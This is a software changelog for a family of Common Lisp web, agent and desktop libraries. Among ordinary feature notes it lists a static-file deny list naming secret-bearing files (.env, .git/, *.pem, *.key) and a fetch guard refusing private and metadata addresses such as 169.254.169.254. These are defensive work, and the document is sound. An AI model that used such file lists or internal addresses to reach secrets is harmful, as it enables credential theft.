- **praxeon/retrieval: `paragraph-chunker`, which cuts a long section at blank lines.** Pass it as
  `(make-corpus store name :chunker (make-instance 'paragraph-chunker))`. A section of up to
  `:long-section` characters (default 1500) stays one chunk with boundary `:whole-section`, as with
  `section-chunker`. A longer one becomes runs of whole paragraphs of up to about `:target`
  characters (default 900), with boundary `:whole-paragraph` and sub-locators `"part 1"`,
  `"part 2"` and so on. A paragraph is never split. A line holding only spaces, tabs or a
  carriage return counts as blank. `chunker-id` includes both settings, so changing either one
  re-chunks the corpus on its next `sync-corpus`. An app that wrote its own chunker for long
  sections can use this one instead. (#322)
- **praxeon/retrieval: an agent can search a corpus.** `(register-corpus-search agent corpus
  embedder render)` registers a means, `"search-documents"` unless `:name` says otherwise. The
  model passes a `query`, and a `match` of `"meaning"` or `"words"`; with a NIL `embedder` only
  `"words"` is offered. It reads each passage as `render` writes it, through `passage->ctx-item`,
  in the order the search returned them, and a sentence when the result is truncated.
  `:on-result` receives the query and the `retrieval-result`, so an app can keep what it will
  cite. `:description`, `:limit` and `:capability` are optional. (#138)
- **praxeon/retrieval: `retrieve`**, the call an agent's search makes. For a corpus it is
  `retrieve-similar` with a default `:limit` of 20; a later version will follow the corpus's
  retrieval strategy (#316) with no change for callers. (#138)
- **cons: `--strict` recompiles the project's own systems before a target runs**, so a warning
  in a fasl that is already current is seen. Use `cons --strict test` in CI. The loader is
  exported as `cons/run:load-system-strictly` for a script that needs the same rule. An app whose
  CI added its own strict-build step as a workaround, such as `scripts/build-strict.lisp`, can
  replace it with `cons --strict test`. (#303)
- **aion/fs: `delete-tree`, a directory-tree delete that never follows a link out of the tree.**
  A Windows junction or other reparse point, or a symbolic link, inside the tree is removed as a
  link, and what it points to is left alone; a root that is a link signals `link-root-refused`.
  `delete-link` removes a link and nothing else, and `link-p` sees Windows junctions, which
  `truename` does not. It needs only UIOP, and `sb-posix` on Unix. An app that removes directory
  trees with `uiop:delete-directory-tree` can use it instead. (#347)
- **aion/fs: `file-attributes`, a file's Windows attributes asked of Windows.** It returns keywords
  such as `:read-only`, `:hidden`, `:directory` and `:reparse-point` through `GetFileAttributesW`,
  with the path passed as UTF-16, so non-ASCII names and names with `[ ]` work; a string is used
  as the native path without being parsed. It signals `file-attributes-error` with the Windows
  error code when Windows cannot answer, and signals on other systems. `aion/windows` re-exports
  it. An app that parses `attrib.exe` for a read-only check can call this instead: `attrib.exe`'s
  output did not decode for a non-ASCII path, and the check answered "not read-only". (#349)
- **hyperion/proxy: the client's address behind a trusted proxy, and one setting for it.**
  (#381) `hyperion/proxy:*trusted-proxy*`, made with `make-proxy-trust` (`:hops N`, or
  `:cidrs` with an optional platform `:header` such as `CF-Connecting-IP`), says which proxies
  the app trusts. `client-address` then reads `X-Forwarded-For`, or the platform's header, only
  as far as those proxies vouch for it, so a forged leftmost entry changes nothing.
  `hyperion/ratelimit:by-address` and the request log's `remote` field use it, so rate limits
  count each real client behind a proxy. `request-scheme` reads `X-Forwarded-Proto` under the
  same setting, for #300. With no setting, the default, nothing changes: the address is
  `:remote-addr`.
- **praxeon: large tool results can be kept out of the prompt and read back by handle, and
  older results cleared in batches.** (#319)
  - `praxeon/actor:offload-tool-results` keeps an agent's tool results in a
    `praxeon/results:result-store` (`make-memory-result-store`, or `praxeon/results-db`'s
    `make-db-result-store` over a mnemosyne connection or pool). A result over `:threshold`
    estimated tokens goes into the conversation as a stand-in naming the tool, its arguments,
    its size, its first lines and a handle.
  - The agent gets a `read-result` means: a range of lines or characters, or the lines holding
    a string, returned exactly as stored.
  - `:clear-budget` replaces older results by short stand-ins in what is sent, in batches that
    take the messages down to `:clear-target`, keeping the last `:keep-recent` results and
    those of the means in `:never-clear`. The history keeps them, and the start of the prompt
    changes only when a batch is cleared.
  - `forget-agent-results` erases a conversation's stored results.
  - Nothing is on by default. `praxeon/bench/tool-results.lisp` measures task success, input
    tokens and the cacheable share under each configuration, with a scripted model or a real one.
- **hermes: email attachments, so an invitation can carry a calendar file.** (#366)
  `make-email` takes `:attachments`, a list of `make-attachment` values: `:filename`,
  `:content-type` with its parameters (`"text/calendar; charset=utf-8; method=REQUEST"`),
  `:content` as a string (sent as UTF-8) or an octet vector, and `:disposition` (`:attachment`,
  or `:inline` with a `:content-id`). SendGrid gets each one base64-encoded in its
  `attachments` array. The dev transport prints each attachment's name, type and size, and
  `dev-last-email` returns the last email it was given, so a test can check that an `.ics` went
  out. A value that cannot be sent signals `invalid-message` when it is made. An email without
  attachments is sent exactly as before.
- **hyperion/server-uv: `*max-head-octets*`, the largest request head accepted before 431.**
  The default is 65,536, the limit the parser has always applied. An app whose clients send
  larger headers can raise it; each connection may then hold that much memory before its
  request is complete. `hyperion/http1:parse-head-limited` takes the limit as an argument, and
  `parse-head` still uses the default. Clack's handler suite sends a 96,000-octet header
  value, which is refused at the default (#375).
- **hyperion/clack-handler-uv: hyperion's own server as a Clack handler.** Load the system,
  then `(clack:clackup app :server :uv)` runs any Clack app on `hyperion/server-uv`, and
  `clack:stop` stops it. The env is Clack's whole environment, including `:script-name`,
  `:request-uri`, `:url-scheme`, `:server-name`, `:server-port`, `:server-protocol` and
  `:remote-port`, with `:path-info` percent-decoded as UTF-8. The response may be a list of
  strings, an octet vector, a pathname, or a delayed response whose responder returns a writer
  taking `(data &key start end close)`; a header whose value is NIL is not sent. `:workers`, or
  `:worker-num` as Woo's handler takes it, sets the worker pool, 16 by default. Clack's own
  handler cases, from Clack 2.1.0, are ported to FiveAM and pass, the streaming case included.
  server-uv's env gains `:server-protocol` and `:remote-port`. (#373)
- **scripts/build-desktop-app.lisp: `--carry <path>` carries a native library of the app's own
  into the bundle.** Give it once per library, for example a PDF renderer in the app's
  repository or a pinned `sqlite3.dll`, which stock Windows does not have. The file is copied
  beside the executable with its license text under `LICENSES/`: the files and directories named
  `LICENSE*`, `COPYING*` or `NOTICE*` beside it or in the directory above, or, for a library that
  ships none, such as public-domain SQLite, the files named by `--carry-license <file>` after its
  `--carry`. If the image has the library open, the app opens the
  copy beside its executable when it starts, and stops with exit code 3 naming the file if the
  copy is missing. An app that added its own post-build copy step for such a library can
  remove it. The build refuses a path with no license text, a path under the tree's `vendor/`,
  and two paths with one file name. (#78)

  On macOS, a carried library that needs another carried library is relinked to the copy beside
  it (`@loader_path/<name>`) and re-signed ad hoc, so carrying Homebrew's `libssl.3.dylib` and
  `libcrypto.3.dylib` works on a Mac without Homebrew; without it the app stopped with "Library
  not loaded" for `libcrypto`. System libraries are never touched. (#78)
- **klio: collections for a site's theme, and a static export.** (#353)
  - `collection` returns the readable documents under a content subdirectory, such as
    `roles/`, sorted by a field with `:sort-by` (a core field such as `date`, or an `extra` key
    such as `start`) and `:order`. A document without the field goes last.
  - `document-field` reads a core field or an `extra` key, with nested values intact, and
    `document-by-slug` finds a readable page by its slug. `tree-collection` and
    `tree-document-by-slug` do the same on a tree.
  - `site-app` binds the tree it serves a request from (`*request-tree*`, `*request-now*`), and
    these functions read it through `current-tree`. A theme that lists a collection therefore
    sees the same tree as the page it is rendering, even when a reload lands mid-request.
  - `export-site` renders every readable page, `index.html` and `404.html` through the site's
    theme functions into a directory for a static host. `:layout` is `:file` (`roles/a.html`)
    or `:directory` (`roles/a/index.html`). It writes nothing unless every page renders. It
    signals `export-refused` for a non-empty directory without `:clean t`, for the content
    directory or one containing it, and for a site that has not booted.
- **klio: a controlled vocabulary checked at load, and a reload on change for development.**
  (#353)
  - `make-vocabulary` declares a list held in one document, such as the skills in `groups`,
    and the paths in other documents that refer to it, such as `skills` on a page or on a
    bullet. `make-site` and `load-tree` take `:vocabularies`. A reference to a label that is not
    in the list, matched exactly, is a load failure naming the referring file and the list's
    file, so boot refuses to start and reload keeps the last good tree. A missing list document
    is a failure too. `vocabulary-entries` and `vocabulary-entry-p` are the lookups for a theme.
  - `watch-site` reloads a site whenever a file in its content directory is edited, added or
    removed, checking every `:interval` seconds, and keeps serving the last good content when
    an edit breaks a file. `stop-watching` stops it. It is for development; how a production
    server is told to reload is recorded, not built, in klio's ADR-0002.
- **klio: RSS and Atom feeds, tag pages, pagination and a search index.** (#353)
  - `site-app` and `export-site` take the same options, from `make-site-options`.
  - `:base-url` turns on `/feed.xml` (RSS 2.0) and `/atom.xml`, with absolute links, newest
    first, for the readable documents that have a `date` (`:feed-collection` limits them to one
    collection, and `:feed-limit` caps them at 20).
  - Each tag has a page at `/tags/<slug>/` (`tag-slug`: `C#` is `c-sharp`, `C++` is
    `c-plus-plus`), through the site's `:tag-theme`.
  - `:per-page` paginates the index and each tag's listing at `/page/2/` and
    `/tags/<slug>/page/2/`; a listing theme gets `*page-number*`, `*page-count*`, `page-url` and
    `tag-url`.
  - `/search.json` lists every readable page (url, title, tags, date, text) for a search box.
  - Every path is an option. `resolve-path` answers them all, for the handler and for the
    export, which now writes each listing, tag page, feed and the search index as well.
- **aion/tz: a zone's UTC offset at an instant, and wall-clock time to UTC, from the system's
  TZif files.** (#367) `(aion/tz:offset "Europe/Kyiv" universal-time)` returns seconds east of
  UTC and the abbreviation. `(aion/tz:local-to-universal zone y mo d h mi)` returns the
  instant of a wall-clock time, and a second value, `:unique`, `:gap` or `:overlap`: a time in
  a spring-forward gap gives the instant of the change, and one in a fall-back overlap gives the
  earlier instant, with the later as a third value. `valid-zone-p` and `zone-names` list what
  the system has. Rules come from `$TZDIR` or `/usr/share/zoneinfo`, including the footer rule
  for instants after a file's last transition, so **a deployment image needs the tzdata
  package**; Windows has no zone directory, and there an app sets `TZDIR`. `parse-tzif`,
  `zone-offset-at` and `zone-local-to-universal` are pure, for use on any TZif bytes.
- **hades/single-instance: a lock that keeps a second copy of a desktop app off the same data
  directory.** `(hades/single-instance:with-single-instance ("app" :on-busy ...) ...)` runs its
  body holding the lock, or calls `:on-busy` when another copy holds it;
  `acquire-single-instance` returns a lock or `:busy`, and `release-single-instance` releases
  it. The operating system releases the lock when the process ends, so a crash does not lock the
  app out. It is scoped to the app's per-user data directory, or `:directory`. An app that wrote
  its own lock for this, with `CreateFileW` share mode 0 or `flock`, can use this instead. It is
  the first code in hades; an app depends on `hades/single-instance` alongside the frameworks.
  (#305)
- **aion/windows/ffi: `create-file-w`** and the constants `+generic-read+`, `+generic-write+`,
  `+open-always+`, `+file-attribute-normal+` and `+error-sharing-violation+`. (#305)
- **hades/credentials: a credential store over the operating system's own.**
  `(store-credential service account secret)`, `(fetch-credential service account)` and
  `(delete-credential service account)` keep a secret by name for the current user; `secret` goes
  in and comes out as an `aion/secret`. A missing item signals `credential-not-found`. On Windows
  the store is Credential Manager. On macOS it is the login Keychain, one generic-password item
  per credential with the item's service and account set to `service` and `account`. Linux
  signals `credential-store-unavailable` until its backend is written, and nothing is written to a
  file instead. A value over 2560 bytes of UTF-8 signals `credential-too-large` on both Windows and
  macOS. An app keeping an API key or password in a file or a setting can move it here. (#357)
- **aion/windows/ffi: Credential Manager bindings**: `cred-write-w`, `cred-read-w`, `cred-delete-w`,
  `cred-free`, the `credential-w` struct and its constants. (#357)
- **aion/darwin: a macOS binding over CoreFoundation and Security.framework** (aion ADR-0004).
  `make-cf-string`, `make-cf-data`, `make-cf-dictionary`, `cf-string-to-lisp`, `cf-data-octets`,
  `cf-constant`, `with-cf` (releases what it binds on every exit), and `osstatus-error` with
  `check-osstatus`. The raw `SecItemAdd`, `SecItemUpdate`, `SecItemCopyMatching` and
  `SecItemDelete` calls are in `aion/darwin/ffi`. macOS only; it uses cffi and the frameworks
  every macOS ships, and adds no dependency. (#357)

### Fixed

- **Directory trees the framework removes are removed without following links.** `cons`'s
  `with-temporary-directory`, `cons` templates, hyperion/update's staging, the build scripts and
  the test fixtures used `uiop:delete-directory-tree`, which on Windows follows a junction inside
  the tree and deletes files outside it. They use `aion/fs:delete-tree` now. (#347)
- **hyperion/server: on Woo, a response with status 429 reaches the client as 429, with its
  headers and body, instead of as an empty 500.** Woo writes a status line from its own table of
  reason phrases, which has no entry for 429 or for the other registered codes 103, 104, 425,
  428, 431 and 511, and it failed to write a response with any of them (#372). So
  `hyperion/ratelimit:wrap-rate-limit`'s refusals, and any handler returning one of those codes,
  reached a client on Woo as `HTTP/1.1 500` with an empty body and no `Retry-After`.
  `hyperion/server:start` now adds a line to Woo's table, before it starts a Woo server, for
  every code from 100 to 599 that has none (`complete-woo-status-lines`). Lines Woo already had
  are unchanged. An app on Woo needs no change. An app that starts Woo without
  `hyperion/server:start` calls `(hyperion/server:complete-woo-status-lines)` once after Woo
  is loaded. Hunchentoot was not affected. A new system, `hyperion/woo`, exists only for its
  suite, `hyperion/woo/tests`, which serves requests through a real Woo server; the gate runs it
  on Linux. It is not for an app: an app that wants Woo declares `clack-handler-woo` itself.
- **hyperion/http1: `reason-phrase` names every registered status code, and gives a code the
  registry does not name an empty phrase instead of "Unknown".** It is now the one table in
  hyperion: the native `:uv` server writes it, so a 429 there goes out as
  `HTTP/1.1 429 Too Many Requests` rather than `HTTP/1.1 429 Unknown`, and the Woo fix above
  takes its lines from it. An empty reason phrase is allowed by HTTP/1.1, and no client acts on
  the phrase. Hyperion core now depends on `hyperion/http1`, which is Coalton only. (#372)
- **aion/secret: `describe` no longer prints a secret's value.** It printed the structure's slot,
  `%VALUE = "..."`, because `describe` does not go through `print-object`. An editor's describe
  command reached it too. (#357)

- **cons conform: the commit-msg hook refuses an AI assistant's identity, not a human whose
  name contains an assistant's name.** `Co-Authored-By: Claude Smith <claude.smith@example.com>`
  was refused. The hook now refuses a name that is an assistant's name alone or followed only by
  model and version words (`Claude`, `Claude Opus 5.5 (1M context)`, `GPT-5`, `Cursor Agent`),
  an address at anthropic.com or openai.com, a `[bot]` account, an assistant's GitHub noreply
  address, and the generated-with footer. The pattern is the `ai_trailer=` line in
  `.githooks/commit-msg`. An app that copied the hook, from `cons conform` or from this tree,
  copies it again. (#311)

- **hyperion/server-uv: a 1xx, 204 or 304 response has no Content-Length and no body.** It
  used to be sent with `Content-Length: 0`, which on a 304 says the resource is empty (RFC 9110
  allows Content-Length on a 304 only as the full response's length). A body a handler returns
  with one of these statuses is now dropped, with the warning `server-uv: dropped the body of a
  response whose status carries none`, instead of being written after the head, where a client
  would read it as the next response. Found by Clack's handler suite (#373).

## v0.1.4 — 2026-09-29

Changes since `v0.1.3`. The tag is on `b68ccd4`.

### An app may have to act

- **mnemosyne: `sslmode=prefer` to another machine refuses to connect when the app has not
  loaded cl+ssl, instead of connecting in plaintext** (#341). mnemosyne uses TLS only if the app
  has loaded cl+ssl. Without it, `prefer`, which is also what a `DATABASE_URL` with no `sslmode`
  means, used to log `db tls unavailable, connecting in plaintext` and connect in plaintext to
  any host. It now does that only for this machine: `localhost`, `127.0.0.1`, `::1` and a Unix
  socket. To any other host it signals `mnemosyne/conn:db-error`: "sslmode=prefer to HOST, which
  is not this machine, needs TLS, and CL+SSL is not loaded in this image. Add "cl+ssl" to your
  application's :depends-on, or set sslmode=disable if a plaintext connection to that host is
  really what you want." `require`, `verify-ca` and `verify-full` refused already.

  An app acts if it connects to a Postgres on another machine, has no `cl+ssl` in its image, and
  relied on `prefer` falling back: it adds `"cl+ssl"` to its `:depends-on`. This departs from
  libpq, whose `prefer` connects in plaintext when the client has no SSL support; the
  maintainer chose to refuse, because #337 removed the cl+ssl that Hunchentoot used to load into
  every macOS and Linux app, and a deployed app would otherwise have lost TLS to its database
  with only a warning.

- **hyperion, praxeon: Hunchentoot is built without SSL on every platform, so it no longer
  loads cl+ssl on macOS and Linux.** `hyperion.asd` and `praxeon.asd` push
  `:hunchentoot-no-ssl` on every platform; it was Windows-only (#337). A macOS desktop app
  that loaded OpenSSL through Hunchentoot exited at startup on a Mac without Homebrew (#332),
  and nothing in the tree serves HTTPS through Hunchentoot.

  **An app acts if it connects to Postgres over TLS through mnemosyne and has no other source
  of cl+ssl.** mnemosyne does not depend on cl+ssl; it uses TLS only if the app has loaded
  it, and until now Hunchentoot loaded it for every macOS and Linux app. After this change,
  such an app sees:
  - with `sslmode=prefer`, `DATABASE_URL`'s default, and a Postgres on this machine
    (`localhost`, `127.0.0.1`, `::1` or a Unix socket): the warning `db tls unavailable,
    connecting in plaintext requested=prefer`, and a plaintext connection, or the server's
    refusal if it only accepts TLS;
  - with `sslmode=prefer` and any other host: the connection is refused with
    "sslmode=prefer to HOST, which is not this machine, needs TLS, and CL+SSL is not loaded in
    this image" (#341);
  - with `sslmode=require`, `verify-ca` or `verify-full`: the connection is refused with
    "sslmode=require needs TLS, and CL+SSL is not loaded in this image".

  The fix is to add `"cl+ssl"` to the app's own `:depends-on`, as mnemosyne's design already
  says. Measured on macOS against a Postgres with SSL enabled on 127.0.0.1: before this change both modes
  connected over TLS; after it, `prefer` connected in plaintext and `require` was refused;
  with the app declaring `cl+ssl`, both connected over TLS again. An app that loads
  `aion/http-client` (the updater, praxeon's LLM calls) still has cl+ssl through it. An app
  that wants Hunchentoot's own SSL acceptor removes `:hunchentoot-no-ssl` from `*features*`
  before `hunchentoot.asd` is read.

- **hyperion/desktop: a shipped app's window icon is carried in its bundle, so it shows on
  other machines.** `run-app :icon` is usually a path in the app's source tree, which in a
  dumped image is the build machine's path. On anyone else's machine `run-app` found no file
  there and passed no icon, so the window and taskbar showed hyperion-view's default icon
  (#74). `scripts/build-desktop-app.lisp` takes `--window-icon <file>` and copies it into the
  bundle as `window-icon.<type>`; `run-app` now passes that copy before the caller's path
  (`hyperion/desktop:bundled-window-icon`, new). **An app acts by adding `--window-icon` to its
  build command**: a `.ico` on Windows, a `.png` on Linux and macOS. Its `run-app :icon`
  argument can stay as it is for development. `--icon` still sets only the `.exe`'s icon on
  Windows.

- **praxeon: a step of a turn that the output limit cuts off ends the turn with
  `output-truncated` instead of passing as finished.** When a completion's stop reason is
  `:max-tokens`, `run-turn` no longer returns its text as the answer and no longer runs the tool
  calls parsed from it, and nothing from the step goes into `agent-history`. It emits a
  `:truncated` event and signals `praxeon/conditions:output-truncated`. That condition is a
  subtype of `deliberation-failure`, so an app's existing handler for `deliberation-failure` or
  `praxeon-error` receives it. With no handler the turn ends at that step with the error; in
  `praxeon/web` the reply shows the error's message. Before, a cut-off answer was returned as
  though it were complete, and a cut-off tool call was run and the model asked again until
  `max-steps` ran out. An app that still wants the cut-off text handles the condition with
  `accept-truncated`. (#326)
- **praxeon: a model whose maximum output is below 8,192 tokens needs a limit set.** The default
  limit is now 8,192 (see Added), and a provider can refuse a request whose limit is above the
  model's maximum. An app on such a model passes `:max-tokens`, sets the agent's `max-tokens`,
  or binds `praxeon/llm:*default-max-tokens*`. (#326)
- **praxeon/translate: a translation is still limited to 2,048 tokens, and a turn's reply can
  now be longer.** `translate` has its own `:max-tokens`, which defaults to 2,048 and did not
  change, and it returns a cut-off translation without signalling, as before. While replies were
  capped at 1,024 tokens, 2,048 left room for the translation; with replies of up to 8,192 it may
  not. An app that translates `run-turn`'s reply, as `praxeon/elise` does, passes `translate` a
  `:max-tokens` large enough for its longest replies. (#326)
- **aion/tls: a `tls-stream` whose transport ends without `close_notify` signals
  `aion/tls:tls-truncated`, a `tls-error`.** It used to return end of file, so data cut short by
  a dropped connection or an attacker read as complete. A caller whose protocol frames its own
  messages can accept it with the `treat-as-end-of-file` restart:
  `(handler-bind ((aion/tls:tls-truncated #'aion/tls:treat-as-end-of-file)) ...)`. (#282 review)

- **A macOS desktop app is now three files and is signed ad hoc, so a friend can open a
  downloaded copy from System Settings.** `scripts/build-desktop-app.lisp` no longer dumps one
  executable on macOS. The bundle directory holds `<name>`, a small launcher compiled from
  `scripts/macos-launcher.c` with `cc`; `sbcl`, the SBCL runtime; and `sbcl.core`, the app's
  core. `scripts/build-dmg.sh` signs the whole `.app` with `codesign --force --deep -s -`, fails
  unless `codesign --verify --deep --strict` passes on the `.app` and on the unpacked
  `.app.tar.gz` update payload, and moves every file in `Contents/MacOS` that is not a Mach-O
  (`sbcl.core`, `VERSION`, `LICENSES/`) to `Contents/Resources`, leaving a symlink.

  On another Mac a downloaded copy used to be reported as damaged, with no way past it but
  `xattr -dr com.apple.quarantine` in a terminal. Now it gets the "Not Opened ... Apple could
  not verify" prompt; after Done, System Settings > Privacy & Security offers **Open Anyway**
  (#332). It is still not notarized.

  An app acts if it packages its own macOS bundle, copies the one executable, or runs
  `codesign` or `otool` on it: the executable is now the launcher, and the runtime is `sbcl`
  beside it. `build-dmg.sh` refuses a bundle built before this change, with the reason. The
  app's arguments reach it unchanged, and the heap is the build's (4096 MB unless the build
  was run with another `--dynamic-space-size`). Linux and Windows builds are unchanged. The
  updater recognises the new shape (`%shipped-image-p` in `hyperion/update`).

  An app that loads OpenSSL (through `aion/http-client`, for example the updater) still exits
  at startup on a Mac without Homebrew, whichever shape it has; that is #78 and #334.

### Added

- **praxeon: an output limit per agent and per turn.** `make-agent` takes `:max-tokens`
  (`agent-max-tokens`), and `run-turn`, `run-turn-through` and `deliberate` take `:max-tokens`.
  The argument overrides the slot. With neither, `praxeon/llm:*default-max-tokens*` applies,
  read when the turn starts. An app that binds `*default-max-tokens*` around
  `run-turn` can stop and set one of these instead; the binding keeps working until it does.
  (#326)
- **praxeon: `praxeon/llm:*default-max-tokens*` is 8,192, up from 1,024.** 1,024 cut off
  ordinary agent turns: the text, a tool call's arguments and a thinking model's thinking all
  count against the limit. It applies to every call made without `:max-tokens`, including
  `generate-structured` and `distil`. The limit is a ceiling, not a charge: providers bill the
  tokens a model generates. `claude-sonnet-5` (`*default-model*`) and `claude-opus-4-8` accept up
  to 128,000, and `qwen2.5` (the `openai-compatible` default model) generates up to 8,192. A long
  reply can take longer than `*read-timeout*` (120 s) to arrive; bind that higher if it does.
  (#326)
- **praxeon/conditions: `output-truncated` and three restarts for it.** The readers are
  `output-truncated-step`, `output-truncated-max-tokens`, `output-truncated-text` and
  `output-truncated-tool-calls`. The restarts, each invoked by the function of the same name:
  `retry-with-max-tokens` asks the model again with a larger limit for the rest of the turn, and
  the retry counts against `max-steps`; `accept-truncated` makes `run-turn` return the cut-off
  text with a second value, `:truncated`; `abandon-turn` makes it return NIL and `:abandoned`.
  `run-turn-through` returns the same keyword as its second value. (#326)
- **praxeon/event: the `:truncated` event**, with `:step`, `:max-tokens` and `:tool-calls`, the
  names of the tool calls that were not run. The `:answer` event for text kept with
  `accept-truncated` carries `:truncated t`. (#326)
- **mnemosyne/conn: a connection pool, so an app can serve requests from more than one
  thread.** `make-pool` takes a backend and `:size` (default 10), and opens connections only
  when they are needed. `with-connection` now takes a pool as well as a backend: with a pool
  it lends one connection for the extent of its body, and a `with-connection` on the same
  pool nested inside it, on the same thread, gets the same connection. `close-pool` closes
  the pool.
  - Before a connection is lent again, a transaction the body left open is rolled back. On
    Postgres the session is then reset as `DISCARD ALL` resets it, except that prepared
    statements are kept: settings, role, advisory locks, temporary tables, `LISTEN`
    registrations and open cursors. A session-level advisory lock, such as
    praxeon/retrieval's per-corpus lock, therefore never passes to the next borrower.
  - A body that exits with an error has its connection closed instead of returned.
  - A checkout that finds every connection lent waits up to `:checkout-timeout` seconds
    (`*checkout-timeout-seconds*`, 30) and then signals `pool-exhausted`, a `db-error`.
  - A connection idle for longer than `:idle-check` seconds (`*idle-check-seconds*`, 30) is
    pinged before it is lent and replaced if the server has closed it.
  - Also new: `call-with-connection`, `pool-open-count`, `pool-idle-count` and `pool-closed`.
    (#325)
- **hyperion/db-connection: `wrap-connection`, for an app that keeps its connection in a
  global.** `(wrap-connection app pool '*db*)`, where `pool` must be a pool, not a backend, binds `*db*` to a connection from the pool for
  each request, so handlers that read `*db*` keep working when the server runs several
  requests at once.
  - When no connection becomes free in time, the answer is 503 with `Retry-After`
    (`*busy-response*`).
  - Inside a streaming body, `*db*` is unbound: the body runs after the request's connection
    has gone back, so it takes one with `with-connection` if it needs one.

  A new system: add `"hyperion/db-connection"` to `:depends-on`. (#325)
- **hyperion/server: `start` and `serve-forever` take `:workers`, the number of threads that
  run handlers**, so one slow handler no longer holds up every other request.
  - On Woo it is passed as `:worker-num`. On the native `:uv` server, the server runs
    handlers on its own `aion/pool` of that size and stops it in `stop`, and
    `server-uv:start` takes `:workers` too. Hunchentoot ignores it, with a warning, because
    Hunchentoot already runs each connection on its own thread.
  - The default, NIL, keeps today's behaviour: one thread for handlers on Woo and on `:uv`.
  - An app that shares one connection across handlers wraps itself in `wrap-connection`
    before it turns this on. The same applies to an app on Hunchentoot today. (#324)

### Fixed

- **hyperion/csrf: `wrap-same-origin` accepts an app on a default port.** An origin configured as
  `http://127.0.0.1:80` refused the app's own requests, because a browser sends
  `Origin: http://127.0.0.1` without the default port. Origins are compared after
  `normalise-origin`, which drops `:80` for http and `:443` for https, and the Host check accepts
  the host with or without the default port. (#302 review)


## v0.1.3 — 2026-09-27

Changes since `v0.1.2`. The tag is on `5c8fd25`.

### An app may have to act

- **hyperion/static: `file-response` no longer serves every file under the root.** It refuses
  what `*default-deny*` matches:
  - dotfiles and dot-directories (`.env`, `.git/`), except `/.well-known/` at the root;
  - editor and backup copies (`*~`, `*.bak`, `*.swp`, `*.orig`);
  - SQL and database files (`*.sql`, `*.sqlite`, `*.sqlite3`, `*.db`);
  - `*.pem`, `*.key` and `*.log`.

  It also refuses a path whose file resolves outside the root through a symbolic link, and a
  path part containing a colon. A refused path returns NIL, as a missing file does, so the
  caller's 404 applies. An app that meant to publish one of these files moves it, or binds
  `*default-deny*`. Matching ignores case and trailing dots and spaces, so `SCHEMA.SQL` and
  `schema.sql.` are refused too. (#296)

### Added

- **hyperion/static: `:deny` and `:allow` on `file-response`, and `make-static-handler`.**
  `:deny` adds patterns to the defaults: `"seed/"` for a directory, `"*.csv"` for a name
  anywhere, `"data/*.json"` for a path. `:allow` serves only paths under the listed prefixes.
  `make-static-handler` returns a handler for a root and logs its effective rules once, when it
  is made. `denied-by` says why a path is refused. (#296)
- **aion/http-client: fetching a URL a user supplied.**
  - `fetch-public` resolves the host itself and refuses the URL, with `fetch-refused` naming the
    reason, when any address it resolves to is loopback, private, link-local (which includes the
    metadata service at 169.254.169.254), or otherwise not public. It connects to the address it
    checked, follows redirects itself (checking every hop the same way, and dropping
    `Authorization` and `Cookie` on a redirect to another origin), and caps the body at
    `*fetch-public-max-body-bytes*` (10 MiB) unless told otherwise.
  - Requests gain `:follow-redirects` (NIL follows none; the default stays 5), `:max-body-bytes`
    (`response-too-large` past it), `:connect-address` (connect to this IP, keeping the URL's
    host name for the Host header, SNI and certificate verification) and `:ca-path`.
  - `address-category` classifies an address. `too-many-redirects` is signalled after
    `:max-redirects` hops.
  - Not on Windows: there dexador uses WinHTTP, and `:connect-address` and `fetch-public` signal
    `pinned-connect-unsupported` rather than connect without the pin. (#295)
- **hyperion/ratelimit: `wrap-rate-limit`, a rate limiter for sign-in, password reset and
  sign-up.** A request is refused with 429 and `Retry-After` once a limit's token bucket for it is
  empty. `make-limit` takes `:capacity`, `:per` (seconds), `:paths`, `:methods` (default POST
  only) and `:key`: `by-address` for the client address, or `by-form-field` for a submitted
  identifier such as the email address, trimmed and lowercased. An account-keyed limit never
  reads the account store, so it does not reveal whether an account exists. `reset-limit` gives
  a key a full bucket, for after a successful sign-in. Buckets are kept by `make-memory-store`,
  one process, at most `:max-keys` of them; a shared store implements `take-token` and
  `forget-bucket`. `*clock-ms*` can be rebound in tests. The recipe for guarding `auth-db`'s
  routes is `hyperion/docs/rate-limit.md`. (#297)

### Fixed

- **praxeon/retrieval: a section is identified by its document, its id and its locale.** Two
  documents may use the same section id, and `sync-document` never touches another document's
  rows. A translation's `:derived-from` names a section in its own document. Before this, two
  documents using the same id were refused by `sync-corpus`, and `sync-document` could delete
  the other document's rows. A chunk's `id` is now computed from its document as well. A chunk
  table made under v0.1.2 needs no change: a chunk keeps its old `id` until its section changes
  and is written again. (#310, review of #306)
- **praxeon/retrieval: `retrieve-similar` reads its candidates and its count of chunks not yet
  embedded in one snapshot**, so an `embed-pending` committing in between can no longer make a
  result that left a chunk out read as `complete`. (#310, review of #306)
- **praxeon/retrieval: `embed-pending` refuses a `:batch-size` that is not a positive integer**
  instead of embedding nothing and returning 0. (#310, review of #306)
- **praxeon: a directly made `openai-compatible` reads the settings of the backend it is for.**
  It has an `:impl`, which defaults to the backend `PRAXEON_LLM_IMPL` names when that is
  `openai`, `ollama` or `openrouter`, so with `PRAXEON_LLM_IMPL=openrouter` it reads
  `PRAXEON_LLM_*` and OpenRouter's URL again. After #291 it always read the `openai` settings.
  (#310, review of #291)

## v0.1.2 — 2026-09-27

Changes since `v0.1.1`. The tag is on `7cf8d72`.

### An app may have to act

- **praxeon/memory-db: `ensure-schema` no longer creates the `vector` extension.** It checks
  `pg_extension` and signals `praxeon/conditions:vector-extension-missing`, naming the database,
  when the extension is absent. On a managed Postgres the app's role usually cannot create it.
  Install it once per database as a role that can: `CREATE EXTENSION vector;`. (#138)
- **praxeon: the shared `PRAXEON_LLM_*` settings apply only to the backend `PRAXEON_LLM_IMPL`
  names.** A role that selects a different backend (`PRAXEON_<ROLE>_IMPL`) takes its settings from
  `PRAXEON_<ROLE>_*` or `PRAXEON_<IMPL>_*` only.
  - If that backend is `anthropic` or `openrouter` and neither `PRAXEON_<ROLE>_API_KEY` nor
    `PRAXEON_<IMPL>_API_KEY` is set, `make-provider-from-env` signals
    `praxeon/conditions:missing-provider-key`, which names both variables.
  - An app whose roles relied on `PRAXEON_LLM_API_KEY` for another backend sets one of those
    variables.
  - The `anthropic` and `openai-compatible` initforms follow the same rule.
  - An empty variable now counts as unset. (#291)
- **praxeon: embedding providers read only embedding variables, and there is no default embedding
  provider.**
  - Each setting comes from `PRAXEON_<ROLE>_EMBED_<SETTING>`, then `PRAXEON_EMBED_<SETTING>`, then
    the backend's own variable, then the backend's default.
